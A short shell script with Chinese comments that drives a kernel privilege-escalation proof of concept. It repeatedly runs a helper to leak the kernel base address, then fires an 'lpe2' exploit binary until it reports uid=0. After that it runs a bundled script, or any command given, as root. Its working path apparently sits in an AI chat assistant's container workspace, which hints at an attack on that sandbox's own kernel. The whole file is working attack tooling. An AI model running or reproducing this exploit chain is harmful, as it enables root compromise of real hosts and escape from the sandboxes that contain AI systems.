#!/bin/sh
# 一条命令：7s 取基址 -> 一次 root -> 跑 bundle.sh（可传自定义 CMD）
cd /home/user/Doubao/chats/38460098737462530/kata-kernel-dump/poc || exit 1
BASE=""
for i in 1 2 3; do
  BASE=$(python3 getbase4.py 2>/dev/null | sed -n 's/.*BASE=\([0-9a-f]*\).*/\1/p' | tail -1)
  [ -n "$BASE" ] && break
  echo "[*] 取基址第 $i 次失败，重试"
done
if [ -z "$BASE" ]; then echo "[!] 取址失败"; exit 1; fi
echo "[*] BASE=0x$BASE"
CMD="${1:-$PWD/bundle.sh}"
for i in 1 2 3; do
  R=$(MODE=lpe KBASE=0x$BASE CMD="$CMD" bin/lpe2 2>&1)
  if echo "$R" | grep -q "back in userspace"; then
    echo "[+] 第 $i 次提权成功"; echo "$R" | sed -n '/uid=0 /,$p' | head -20; exit 0
  fi
  echo "[*] 第 $i 次: $(echo "$R" | tail -1)"
done
echo "[!] 三次均失败"; exit 1
